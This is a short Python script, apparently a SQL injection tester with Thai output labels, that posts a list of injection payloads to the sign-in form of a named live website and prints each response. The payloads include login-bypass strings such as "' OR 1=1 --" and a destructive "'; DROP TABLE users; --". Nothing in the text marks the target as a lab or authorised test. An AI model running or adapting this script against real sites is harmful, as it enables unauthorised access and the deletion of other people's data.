# ex_sqltest.py
import requests

url = "https://nemobux.rdcw.xyz/auth/signin"

payloads = [
    "' OR '1'='1",
    "' OR 'a'='a",
    "' OR 1=1 --",
    "'; DROP TABLE users; --",
]

for p in payloads:
    data = {"username": p, "password": "x"}
    response = requests.post(url, data=data)

    print(f"🚀 ทดสอบ payload: {p}")
    print(f"ผลลัพธ์: {response.text}\n")
